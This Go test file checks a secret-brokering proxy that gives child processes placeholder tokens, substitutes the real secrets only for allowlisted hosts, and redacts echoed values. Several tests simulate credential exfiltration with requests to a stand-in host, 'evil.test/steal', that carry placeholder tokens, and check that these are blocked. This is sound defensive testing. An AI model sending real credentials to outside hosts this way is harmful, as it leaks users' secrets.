package broker

import (
	"bytes"
	"crypto/x509"
	"encoding/base64"
	"encoding/pem"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func TestChildEnvModernNodeAndCABundle(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {}))
	defer upstream.Close()
	cert := upstream.Certificate()
	rootPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: cert.Raw})
	rootPath := filepath.Join(t.TempDir(), "system-roots.pem")
	if err := os.WriteFile(rootPath, rootPEM, 0600); err != nil {
		t.Fatalf("write system root: %v", err)
	}
	t.Setenv("SSL_CERT_FILE", rootPath)

	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:    "TOKEN",
			Value:      "ca-bundle-secret-value-123456",
			AllowHosts: []string{"127.0.0.1"},
		}},
		TempRoot: t.TempDir(),
	})
	env := b.ChildEnv()
	if env["NODE_USE_ENV_PROXY"] != "1" {
		t.Fatalf("NODE_USE_ENV_PROXY = %q, want 1", env["NODE_USE_ENV_PROXY"])
	}
	caPath := b.CAPath()
	bundlePath := b.CABundlePath()
	if caPath == "" || bundlePath == "" || caPath == bundlePath {
		t.Fatalf("unexpected CA paths: ca=%q bundle=%q", caPath, bundlePath)
	}
	if env["NODE_EXTRA_CA_CERTS"] != caPath {
		t.Fatalf("NODE_EXTRA_CA_CERTS = %q, want %q", env["NODE_EXTRA_CA_CERTS"], caPath)
	}
	for _, key := range []string{"SSL_CERT_FILE", "REQUESTS_CA_BUNDLE", "CURL_CA_BUNDLE", "DENO_CERT", "GIT_SSL_CAINFO"} {
		if env[key] != bundlePath {
			t.Fatalf("%s = %q, want %q", key, env[key], bundlePath)
		}
	}
	caPEM, err := os.ReadFile(caPath)
	if err != nil {
		t.Fatalf("read CA: %v", err)
	}
	bundlePEM, err := os.ReadFile(bundlePath)
	if err != nil {
		t.Fatalf("read CA bundle: %v", err)
	}
	if strings.Contains(string(bundlePEM), "PRIVATE KEY") {
		t.Fatal("CA bundle contains private key material")
	}
	if !bytes.Contains(bundlePEM, rootPEM) {
		t.Fatal("CA bundle does not include the system root bundle")
	}
	if !bytes.Contains(bundlePEM, caPEM) {
		t.Fatal("CA bundle does not include the ephemeral CA certificate")
	}
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(bundlePEM) {
		t.Fatal("CA bundle is not valid PEM")
	}
}

func TestURLSecretPathShapingAndPolicy(t *testing.T) {
	t.Parallel()
	const realPath = "/services/T111/B222/REAL_WEBHOOK_SECRET"
	const realQuery = "key=QUERY_WEBHOOK_SECRET"

	var (
		mu       sync.Mutex
		gotPath  string
		gotQuery string
		gotBody  string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		mu.Lock()
		gotPath = r.URL.Path
		gotQuery = r.URL.RawQuery
		gotBody = string(body)
		mu.Unlock()
		w.Header().Set("X-Echo-Path", r.URL.Path)
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "echo:"+r.URL.Path+"?"+r.URL.RawQuery)
	}))
	defer upstream.Close()

	secretVal := upstream.URL + realPath + "?" + realQuery
	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:    "SLACK_WEBHOOK",
			Value:      secretVal,
			AllowHosts: []string{"127.0.0.1"},
			AllowPaths: []string{"/services/*"},
		}},
		TempRoot:          t.TempDir(),
		UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
	})
	placeholder := b.Placeholders()["SLACK_WEBHOOK"]
	if b.ChildEnv()["SLACK_WEBHOOK"] != placeholder {
		t.Fatal("ChildEnv placeholder does not match Placeholders")
	}
	parsed, err := url.Parse(placeholder)
	if err != nil {
		t.Fatalf("parse shaped placeholder: %v", err)
	}
	upstreamURL, err := url.Parse(upstream.URL)
	if err != nil {
		t.Fatal(err)
	}
	if parsed.Scheme != "https" || parsed.Host != upstreamURL.Host || parsed.User != nil || parsed.RawQuery != "" {
		t.Fatal("webhook placeholder did not preserve only scheme and host")
	}
	core := strings.TrimPrefix(parsed.Path, "/")
	if !strings.HasPrefix(parsed.Path, "/") || !strings.HasPrefix(core, "wh_tok_") || len(core) != len("wh_tok_")+32 {
		t.Fatalf("unexpected webhook placeholder path length %d", len(parsed.Path))
	}
	for _, leak := range []string{"REAL_WEBHOOK_SECRET", "QUERY_WEBHOOK_SECRET", "/services", "T111", "B222"} {
		if strings.Contains(placeholder, leak) {
			t.Fatal("webhook placeholder leaked source URL material")
		}
	}

	client := newChildClient(t, b)
	req, err := http.NewRequest(http.MethodPost, placeholder+"/extra?child=1", strings.NewReader("payload"))
	if err != nil {
		t.Fatal(err)
	}
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	body, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if err != nil {
		t.Fatalf("read body: %v", err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	mu.Lock()
	path, query, upstreamBody := gotPath, gotQuery, gotBody
	mu.Unlock()
	if path != realPath+"/extra" {
		t.Fatalf("upstream path mismatch: got len=%d", len(path))
	}
	if query != realQuery+"&child=1" {
		t.Fatalf("upstream query mismatch: got len=%d", len(query))
	}
	if upstreamBody != "payload" {
		t.Fatal("upstream body mismatch")
	}
	if strings.Contains(string(body), "REAL_WEBHOOK_SECRET") || strings.Contains(string(body), "QUERY_WEBHOOK_SECRET") {
		t.Fatal("response body leaked secret path or query")
	}
	if strings.Contains(resp.Header.Get("X-Echo-Path"), "REAL_WEBHOOK_SECRET") {
		t.Fatal("response header leaked secret path")
	}
	if !strings.Contains(string(body), redactedMarker) {
		t.Fatal("echoed secret path was not redacted")
	}

	dialed := blockUpstreamDials(t, b)
	evilReq, err := http.NewRequest(http.MethodPost, "https://evil.test"+parsed.Path, nil)
	if err != nil {
		t.Fatal(err)
	}
	evilResp, err := client.Do(evilReq)
	if err != nil {
		t.Fatalf("blocked Do: %v", err)
	}
	evilBody, err := io.ReadAll(evilResp.Body)
	_ = evilResp.Body.Close()
	if err != nil {
		t.Fatalf("read blocked body: %v", err)
	}
	if evilResp.StatusCode != http.StatusForbidden {
		t.Fatalf("blocked status = %d, want 403", evilResp.StatusCode)
	}
	blocked := decodeForbiddenBody(t, evilBody)
	if blocked.Error != "withhold_broker_blocked" || blocked.VarName != "SLACK_WEBHOOK" || blocked.Host != "evil.test" ||
		blocked.Method != http.MethodPost || blocked.Path != "/[WITHHELD]" {
		t.Fatalf("unexpected blocked response metadata: %+v", blocked)
	}
	if strings.Contains(string(evilBody), "REAL_WEBHOOK_SECRET") || strings.Contains(string(evilBody), "wh_tok_") {
		t.Fatal("blocked response body leaked placeholder or secret")
	}
	if dialed.Load() != 0 {
		t.Fatalf("broker dialed upstream %d times, want 0", dialed.Load())
	}
	stats := b.Stats()
	if stats.Blocked != 1 || stats.Injected != 1 {
		t.Fatalf("unexpected stats: injected=%d blocked=%d", stats.Injected, stats.Blocked)
	}
}

func TestURLUserinfoShapingAndBasicAuth(t *testing.T) {
	t.Parallel()
	t.Run("username and password", func(t *testing.T) {
		const realUser = "realuser"
		const realPass = "realpass"
		creds := realUser + ":" + realPass
		encodedCreds := base64.StdEncoding.EncodeToString([]byte(creds))

		var (
			mu      sync.Mutex
			gotAuth string
			gotPath string
		)
		upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			user, pass, _ := r.BasicAuth()
			auth := r.Header.Get("Authorization")
			mu.Lock()
			gotAuth = auth
			gotPath = r.URL.Path
			mu.Unlock()
			w.Header().Set("X-Echo-Auth", auth)
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, auth+"\n"+user+":"+pass+"\n"+encodedCreds)
		}))
		defer upstream.Close()

		u, err := url.Parse(upstream.URL)
		if err != nil {
			t.Fatal(err)
		}
		u.User = url.UserPassword(realUser, realPass)
		u.Path = "/v1"
		b := startSingleSecretTLSBroker(t, "BASIC_API", u.String(), upstreamTLSConfig(t, upstream))
		placeholder := b.Placeholders()["BASIC_API"]
		parsed, err := url.Parse(placeholder)
		if err != nil {
			t.Fatal(err)
		}
		if parsed.User == nil || parsed.User.Username() != "wh" || parsed.Path != "/v1" || parsed.Host != u.Host {
			t.Fatal("unexpected Basic Auth placeholder structure")
		}
		pass, ok := parsed.User.Password()
		if !ok || !strings.HasPrefix(pass, "wh_tok_") || len(pass) != len("wh_tok_")+32 {
			t.Fatal("unexpected Basic Auth placeholder password token")
		}
		for _, leak := range []string{realUser, realPass, creds} {
			if strings.Contains(placeholder, leak) {
				t.Fatal("Basic Auth placeholder leaked real credentials")
			}
		}

		client := newChildClient(t, b)
		req, err := http.NewRequest(http.MethodGet, parsed.String(), nil)
		if err != nil {
			t.Fatal(err)
		}
		req.SetBasicAuth("wh", pass)
		resp, err := client.Do(req)
		if err != nil {
			t.Fatalf("Do: %v", err)
		}
		body, err := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if err != nil {
			t.Fatalf("read body: %v", err)
		}
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("status = %d, want 200", resp.StatusCode)
		}
		mu.Lock()
		auth, path := gotAuth, gotPath
		mu.Unlock()
		if path != "/v1" {
			t.Fatalf("upstream path = %q, want /v1", path)
		}
		if auth != "Basic "+encodedCreds {
			t.Fatal("upstream did not receive Basic credentials for real user and password")
		}
		if decoded, ok := testDecodeBasic(auth); !ok || decoded != creds {
			t.Fatal("upstream Basic Auth did not decode to real credentials")
		}
		if strings.Contains(string(body), realUser) || strings.Contains(string(body), realPass) ||
			strings.Contains(string(body), encodedCreds) || strings.Contains(resp.Header.Get("X-Echo-Auth"), encodedCreds) {
			t.Fatal("response leaked Basic Auth credentials")
		}
		if !strings.Contains(string(body), redactedMarker) {
			t.Fatal("Basic Auth response was not redacted")
		}

		dialed := blockUpstreamDials(t, b)
		evilReq, err := http.NewRequest(http.MethodGet, "https://evil.test/steal", nil)
		if err != nil {
			t.Fatal(err)
		}
		evilReq.Header.Set("Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte("wh:"+pass)))
		evilResp, err := client.Do(evilReq)
		if err != nil {
			t.Fatalf("blocked Do: %v", err)
		}
		evilBody, err := io.ReadAll(evilResp.Body)
		_ = evilResp.Body.Close()
		if err != nil {
			t.Fatalf("read blocked body: %v", err)
		}
		if evilResp.StatusCode != http.StatusForbidden {
			t.Fatalf("blocked status = %d, want 403", evilResp.StatusCode)
		}
		blocked := decodeForbiddenBody(t, evilBody)
		if blocked.Error != "withhold_broker_blocked" || blocked.VarName != "BASIC_API" || blocked.Host != "evil.test" || blocked.Path != "/steal" {
			t.Fatalf("unexpected blocked response metadata: %+v", blocked)
		}
		if strings.Contains(string(evilBody), realPass) || strings.Contains(string(evilBody), encodedCreds) || strings.Contains(string(evilBody), "wh_tok_") {
			t.Fatal("blocked Basic Auth response leaked credential material")
		}
		if dialed.Load() != 0 {
			t.Fatalf("broker dialed upstream %d times, want 0", dialed.Load())
		}
	})

	t.Run("single token userinfo", func(t *testing.T) {
		const realUser = "sentrykey-secret"
		encodedCreds := base64.StdEncoding.EncodeToString([]byte(realUser + ":"))
		var (
			mu       sync.Mutex
			auths    []string
			gotPaths []string
		)
		upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			user, pass, _ := r.BasicAuth()
			auth := r.Header.Get("Authorization")
			mu.Lock()
			auths = append(auths, auth)
			gotPaths = append(gotPaths, r.URL.Path)
			mu.Unlock()
			w.Header().Set("X-Echo-Auth", auth)
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, auth+"\n"+user+":"+pass+"\n"+encodedCreds)
		}))
		defer upstream.Close()

		u, err := url.Parse(upstream.URL)
		if err != nil {
			t.Fatal(err)
		}
		u.User = url.User(realUser)
		u.Path = "/42"
		b := startSingleSecretTLSBroker(t, "SENTRY_DSN", u.String(), upstreamTLSConfig(t, upstream))
		placeholder := b.Placeholders()["SENTRY_DSN"]
		parsed, err := url.Parse(placeholder)
		if err != nil {
			t.Fatal(err)
		}
		if parsed.User == nil {
			t.Fatal("unexpected single-token placeholder structure")
		}
		placeholderToken := parsed.User.Username()
		if !strings.HasPrefix(placeholderToken, "wh_tok_") || len(placeholderToken) != len("wh_tok_")+32 {
			t.Fatal("unexpected single-token placeholder username")
		}
		if _, hasPass := parsed.User.Password(); hasPass || parsed.Path != "/42" || parsed.Host != u.Host {
			t.Fatal("unexpected single-token placeholder userinfo or path")
		}
		if strings.Contains(placeholder, realUser) {
			t.Fatal("single-token placeholder leaked real username")
		}

		client := newChildClient(t, b)
		req, err := http.NewRequest(http.MethodGet, parsed.String(), nil)
		if err != nil {
			t.Fatal(err)
		}
		req.SetBasicAuth(placeholderToken, "")
		resp, err := client.Do(req)
		if err != nil {
			t.Fatalf("Do: %v", err)
		}
		body, err := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if err != nil {
			t.Fatalf("read body: %v", err)
		}
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("status = %d, want 200", resp.StatusCode)
		}
		mu.Lock()
		gotAuth := auths[0]
		paths := append([]string(nil), gotPaths...)
		mu.Unlock()
		if len(paths) == 0 || paths[0] != "/42" {
			t.Fatal("upstream path mismatch for single-token userinfo")
		}
		wantBasic := "Basic " + encodedCreds
		if gotAuth != wantBasic {
			t.Fatal("upstream did not receive expected Basic credentials for single-token userinfo")
		}
		if strings.Contains(string(body), realUser) || strings.Contains(string(body), encodedCreds) ||
			strings.Contains(resp.Header.Get("X-Echo-Auth"), encodedCreds) {
			t.Fatal("response leaked single-token credentials")
		}
		if !strings.Contains(string(body), redactedMarker) {
			t.Fatal("single-token response was not redacted")
		}

		bearerReq, err := http.NewRequest(http.MethodGet, parsed.Scheme+"://"+parsed.Host+"/42", nil)
		if err != nil {
			t.Fatal(err)
		}
		bearerReq.Header.Set("Authorization", "Bearer "+placeholderToken)
		bearerResp, err := client.Do(bearerReq)
		if err != nil {
			t.Fatalf("bearer Do: %v", err)
		}
		_, _ = io.ReadAll(bearerResp.Body)
		_ = bearerResp.Body.Close()
		if bearerResp.StatusCode != http.StatusOK {
			t.Fatalf("bearer status = %d, want 200", bearerResp.StatusCode)
		}
		mu.Lock()
		bearerAuth := auths[len(auths)-1]
		mu.Unlock()
		if bearerAuth != "Bearer "+realUser {
			t.Fatal("upstream did not receive real username for Bearer extraction")
		}

		dialed := blockUpstreamDials(t, b)
		evilReq, err := http.NewRequest(http.MethodGet, "https://evil.test/steal", nil)
		if err != nil {
			t.Fatal(err)
		}
		evilReq.Header.Set("Authorization", "Basic "+base64.StdEncoding.EncodeToString([]byte(placeholderToken+":")))
		evilResp, err := client.Do(evilReq)
		if err != nil {
			t.Fatalf("blocked Do: %v", err)
		}
		evilBody, err := io.ReadAll(evilResp.Body)
		_ = evilResp.Body.Close()
		if err != nil {
			t.Fatalf("read blocked body: %v", err)
		}
		if evilResp.StatusCode != http.StatusForbidden {
			t.Fatalf("blocked status = %d, want 403", evilResp.StatusCode)
		}
		blocked := decodeForbiddenBody(t, evilBody)
		if blocked.Error != "withhold_broker_blocked" || blocked.VarName != "SENTRY_DSN" || blocked.Host != "evil.test" {
			t.Fatalf("unexpected blocked response metadata: %+v", blocked)
		}
		if strings.Contains(string(evilBody), realUser) || strings.Contains(string(evilBody), encodedCreds) || strings.Contains(string(evilBody), "wh_tok_") {
			t.Fatal("blocked single-token response leaked credential material")
		}
		if dialed.Load() != 0 {
			t.Fatalf("broker dialed upstream %d times, want 0", dialed.Load())
		}
	})
}

func TestURLShapingFallsBackWhenHostNotAllowed(t *testing.T) {
	t.Parallel()
	const rawURL = "https://hooks.example.test/services/T111/SECRET_PATH_VALUE"
	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:    "WEBHOOK",
			Value:      rawURL,
			AllowHosts: []string{"allowed.example.test"},
		}},
		TempRoot: t.TempDir(),
	})
	placeholder := b.Placeholders()["WEBHOOK"]
	if !strings.HasPrefix(placeholder, "wh_tok_") || len(placeholder) != len("wh_tok_")+32 {
		t.Fatalf("disallowed-host URL placeholder was shaped (len=%d)", len(placeholder))
	}
	if strings.Contains(placeholder, "example.test") || strings.Contains(placeholder, "SECRET") || strings.Contains(placeholder, "/") {
		t.Fatal("disallowed-host URL placeholder leaked URL components")
	}
	if b.ChildEnv()["WEBHOOK"] != placeholder {
		t.Fatal("ChildEnv placeholder does not match Placeholders")
	}
}

func TestJWTShaping(t *testing.T) {
	t.Parallel()
	const realUserClaim = "JWT_REAL_CLAIM_VALUE"
	headerSeg := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"HS256","typ":"JWT"}`))
	payloadSeg := base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"real-user","claim":"` + realUserClaim + `"}`))
	sigSeg := base64.RawURLEncoding.EncodeToString([]byte("real-jwt-signature-secret-material"))
	realJWT := headerSeg + "." + payloadSeg + "." + sigSeg

	var (
		mu      sync.Mutex
		gotAuth string
		gotBody string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		auth := r.Header.Get("Authorization")
		mu.Lock()
		gotAuth = auth
		gotBody = string(body)
		mu.Unlock()
		w.Header().Set("X-Echo-Auth", auth)
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, auth+"\n"+string(body))
	}))
	defer upstream.Close()

	b := startSingleSecretTLSBroker(t, "SUPABASE_JWT", realJWT, upstreamTLSConfig(t, upstream))
	placeholder := b.Placeholders()["SUPABASE_JWT"]
	parts := strings.Split(placeholder, ".")
	if len(parts) != 3 {
		t.Fatalf("JWT placeholder has %d segments, want 3", len(parts))
	}
	if parts[0] != jwtDummyHeader || parts[1] != jwtDummyPayload {
		t.Fatal("JWT placeholder did not use dummy header and payload")
	}
	if !strings.HasPrefix(parts[2], "wh_tok_") || len(parts[2]) != len("wh_tok_")+32 {
		t.Fatal("unexpected JWT placeholder signature token")
	}
	for _, leak := range []string{headerSeg, payloadSeg, sigSeg, realUserClaim} {
		if strings.Contains(placeholder, leak) {
			t.Fatal("JWT placeholder leaked real JWT material")
		}
	}

	client := newChildClient(t, b)
	req, err := http.NewRequest(http.MethodPost, upstream.URL+"/jwt", strings.NewReader("token="+placeholder))
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+placeholder)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	respBody, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if err != nil {
		t.Fatalf("read body: %v", err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	mu.Lock()
	auth, upstreamBody := gotAuth, gotBody
	mu.Unlock()
	if auth != "Bearer "+realJWT {
		t.Fatal("upstream did not receive real JWT in Authorization")
	}
	if upstreamBody != "token="+realJWT {
		t.Fatal("upstream did not receive real JWT in body")
	}
	if strings.Contains(string(respBody), realJWT) || strings.Contains(resp.Header.Get("X-Echo-Auth"), realJWT) {
		t.Fatal("response leaked real JWT")
	}
	if !strings.Contains(string(respBody), redactedMarker) {
		t.Fatal("JWT response was not redacted")
	}

	dialed := blockUpstreamDials(t, b)
	evilReq, err := http.NewRequest(http.MethodPost, "https://evil.test/steal", nil)
	if err != nil {
		t.Fatal(err)
	}
	evilReq.Header.Set("Authorization", "Bearer "+placeholder)
	evilResp, err := client.Do(evilReq)
	if err != nil {
		t.Fatalf("blocked Do: %v", err)
	}
	evilBody, err := io.ReadAll(evilResp.Body)
	_ = evilResp.Body.Close()
	if err != nil {
		t.Fatalf("read blocked body: %v", err)
	}
	if evilResp.StatusCode != http.StatusForbidden || !strings.Contains(string(evilBody), "withhold_broker_blocked") {
		t.Fatalf("blocked status = %d, want 403", evilResp.StatusCode)
	}
	if strings.Contains(string(evilBody), realJWT) || strings.Contains(string(evilBody), "wh_tok_") {
		t.Fatal("blocked JWT response leaked credential material")
	}

	coreReq, err := http.NewRequest(http.MethodPost, "https://evil.test/steal-core", nil)
	if err != nil {
		t.Fatal(err)
	}
	coreReq.Header.Set("X-Signature", parts[2])
	coreResp, err := client.Do(coreReq)
	if err != nil {
		t.Fatalf("blocked core Do: %v", err)
	}
	coreBody, err := io.ReadAll(coreResp.Body)
	_ = coreResp.Body.Close()
	if err != nil {
		t.Fatalf("read blocked core body: %v", err)
	}
	if coreResp.StatusCode != http.StatusForbidden || !strings.Contains(string(coreBody), "withhold_broker_blocked") {
		t.Fatalf("blocked core status = %d, want 403", coreResp.StatusCode)
	}
	if dialed.Load() != 0 {
		t.Fatalf("broker dialed upstream %d times, want 0", dialed.Load())
	}
}

func TestExplicitPlaceholderTemplate(t *testing.T) {
	t.Parallel()
	const secretVal = "real-stripe-secret-value-987654"
	var (
		mu      sync.Mutex
		gotAuth string
		gotBody string
	)
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		auth := r.Header.Get("Authorization")
		mu.Lock()
		gotAuth = auth
		gotBody = string(body)
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, auth+"\n"+string(body))
	}))
	defer upstream.Close()

	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:     "STRIPE_KEY",
			Value:       secretVal,
			AllowHosts:  []string{"127.0.0.1"},
			Placeholder: "sk-*",
		}},
		TempRoot:          t.TempDir(),
		UpstreamTLSConfig: upstreamTLSConfig(t, upstream),
	})
	placeholder := b.Placeholders()["STRIPE_KEY"]
	if !strings.HasPrefix(placeholder, "sk-wh_tok_") || len(placeholder) != len("sk-")+len("wh_tok_")+32 {
		t.Fatalf("template placeholder has unexpected shape (len=%d)", len(placeholder))
	}
	if strings.Contains(placeholder, secretVal) {
		t.Fatal("template placeholder leaked secret value")
	}

	client := newChildClient(t, b)
	req, err := http.NewRequest(http.MethodPost, upstream.URL+"/charge", strings.NewReader(`{"key":"`+placeholder+`"}`))
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+placeholder)
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("Do: %v", err)
	}
	body, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if err != nil {
		t.Fatalf("read body: %v", err)
	}
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	mu.Lock()
	auth, upstreamBody := gotAuth, gotBody
	mu.Unlock()
	if auth != "Bearer "+secretVal {
		t.Fatal("upstream did not receive real secret in Authorization")
	}
	if upstreamBody != `{"key":"`+secretVal+`"}` {
		t.Fatal("upstream did not receive real secret in body")
	}
	if strings.Contains(string(body), secretVal) {
		t.Fatal("response leaked real secret")
	}
	if !strings.Contains(string(body), redactedMarker) {
		t.Fatal("template response was not redacted")
	}

	invalidTemplates := []string{
		"*",
		"sk-*\n",
	}
	for _, template := range invalidTemplates {
		b, err := Start(Options{
			Secrets: []Secret{{
				VarName:     "TOKEN",
				Value:       "placeholder-validation-secret",
				AllowHosts:  []string{"127.0.0.1"},
				Placeholder: template,
			}},
			TempRoot: t.TempDir(),
		})
		if err == nil {
			if b != nil {
				_ = b.Close()
			}
			t.Fatalf("Start accepted invalid placeholder template (len=%d)", len(template))
		}
		if b != nil {
			t.Fatal("Start returned broker alongside placeholder error")
		}
	}

	b2 := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:     "WH_KEY",
			Value:       "colon-template-secret-value",
			AllowHosts:  []string{"127.0.0.1"},
			Placeholder: "wh:*",
		}},
		TempRoot: t.TempDir(),
	})
	whPlaceholder := b2.Placeholders()["WH_KEY"]
	if !strings.HasPrefix(whPlaceholder, "wh:wh_tok_") || len(whPlaceholder) != len("wh:")+len("wh_tok_")+32 {
		t.Fatalf("colon template placeholder has unexpected shape (len=%d)", len(whPlaceholder))
	}
}

func TestChildEnvClearsNoProxy(t *testing.T) {
	t.Parallel()
	b := startTestBroker(t, Options{
		Secrets: []Secret{{
			VarName:    "API_KEY",
			Value:      "sk-noproxy-test-1234",
			AllowHosts: []string{"api.example.com"},
		}},
		TempRoot: t.TempDir(),
	})
	env := b.ChildEnv()
	for _, k := range []string{"NO_PROXY", "no_proxy"} {
		val, ok := env[k]
		if !ok || val != "" {
			t.Fatalf("ChildEnv()[%q] = (%q, %v), want empty string present", k, val, ok)
		}
	}
	bundlePath := b.CABundlePath()
	for _, k := range []string{
		"SSL_CERT_FILE", "REQUESTS_CA_BUNDLE", "CURL_CA_BUNDLE",
		"AWS_CA_BUNDLE", "PIP_CERT", "CARGO_HTTP_CAINFO", "npm_config_cafile",
		"DENO_CERT", "GIT_SSL_CAINFO",
	} {
		if env[k] != bundlePath {
			t.Fatalf("ChildEnv()[%q] = %q, want %q", k, env[k], bundlePath)
		}
	}
}

func TestBuildCABundleMergesParentToolCAEnvVars(t *testing.T) {
	dir := t.TempDir()
	corpPEM := []byte("-----BEGIN CERTIFICATE-----\nMIIB_CORP_CA_TEST\n-----END CERTIFICATE-----\n")
	corpPath := filepath.Join(dir, "corp-ca.pem")
	if err := os.WriteFile(corpPath, corpPEM, 0o600); err != nil {
		t.Fatal(err)
	}
	for _, envVar := range []string{
		"AWS_CA_BUNDLE",
		"PIP_CERT",
		"CARGO_HTTP_CAINFO",
		"npm_config_cafile",
		"pnpm_config_cafile",
		"YARN_HTTPS_CA_FILE_PATH",
		"GRPC_DEFAULT_SSL_ROOTS_FILE_PATH",
		"CLOUDSDK_CORE_CUSTOM_CA_CERTS_FILE",
		"COMPOSER_CAFILE",
		"DENO_CERT",
		"GIT_SSL_CAINFO",
	} {
		t.Run(envVar, func(t *testing.T) {
			t.Setenv(envVar, corpPath)
			bundle := buildCABundle([]byte("-----BEGIN CERTIFICATE-----\nEPHEMERAL\n-----END CERTIFICATE-----\n"))
			if !bytes.Contains(bundle, corpPEM) {
				t.Fatalf("buildCABundle did not include parent cert from %s", envVar)
			}
			if !bytes.Contains(bundle, []byte("EPHEMERAL")) {
				t.Fatal("buildCABundle missing ephemeral CA")
			}
		})
	}
}

func TestPathSecretPreservesPercentEncodingAndUserinfoScrubGuard(t *testing.T) {
	t.Parallel()
	var gotRequestURI string
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotRequestURI = r.RequestURI
		w.WriteHeader(http.StatusOK)
	}))
	defer upstream.Close()

	realURL := upstream.URL + "/hooks/a%2Fb"
	b := startSingleSecretTLSBroker(t, "WEBHOOK_URL", realURL, upstreamTLSConfig(t, upstream))
	client := newChildClient(t, b)

	resp, err := client.Get(b.Placeholders()["WEBHOOK_URL"] + "/event")
	if err != nil {
		t.Fatalf("Get: %v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	if gotRequestURI != "/hooks/a%2Fb/event" {
		t.Fatalf("upstream RequestURI = %q, want %q", gotRequestURI, "/hooks/a%2Fb/event")
	}

	// Verify loopback userinfo shaping does not add a password matching the username to scrubExtra.
	allow := hostAllowlist{exact: map[string]struct{}{"127.0.0.1": {}}}
	shaped, ok := shapeURLPlaceholder("http://postgres:postgres@127.0.0.1:8080/db", allow, "wh_tok_1234567890abcdef1234567890abcdef")
	if !ok {
		t.Fatal("expected loopback URL with userinfo to be shaped")
	}
	for _, pat := range shaped.scrubExtra {
		if pat == "postgres" {
			t.Fatal("scrubExtra must not include bare username-matching password 'postgres'")
		}
	}
}

func TestInferredVarPlaceholderAndPrecedence(t *testing.T) {
	t.Parallel()
	const tok = "wh_tok_0123456789abcdef0123456789abcdef"
	allow := hostAllowlist{exact: map[string]struct{}{"api.openai.com": {}}}

	if got := shapePlaceholder(Secret{VarName: "OPENAI_API_KEY", Value: "sk-proj-real"}, allow, tok); got.placeholder != "sk-"+tok {
		t.Fatalf("OPENAI_API_KEY placeholder = %q, want %q", got.placeholder, "sk-"+tok)
	}
	if got := shapePlaceholder(Secret{VarName: "ANTHROPIC_API_KEY", Value: "sk-ant-real"}, allow, tok); got.placeholder != "sk-ant-"+tok {
		t.Fatalf("ANTHROPIC_API_KEY placeholder = %q, want %q", got.placeholder, "sk-ant-"+tok)
	}
	if got := shapePlaceholder(Secret{VarName: "CUSTOM_API_KEY", Value: "real"}, allow, tok); got.placeholder != tok {
		t.Fatalf("CUSTOM_API_KEY placeholder = %q, want %q", got.placeholder, tok)
	}
	// Explicit placeholder overrides inferred var shape.
	if got := shapePlaceholder(Secret{VarName: "OPENAI_API_KEY", Value: "sk-proj-real", Placeholder: "custom-*"}, allow, tok); got.placeholder != "custom-"+tok {
		t.Fatalf("explicit placeholder = %q, want %q", got.placeholder, "custom-"+tok)
	}
	// URL and JWT shaping take precedence over inferred var shape.
	jwtVal := "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.real-sig"
	if got := shapePlaceholder(Secret{VarName: "OPENAI_API_KEY", Value: jwtVal}, allow, tok); got.kind != shapeJWT {
		t.Fatalf("JWT precedence kind = %v, want shapeJWT", got.kind)
	}
}
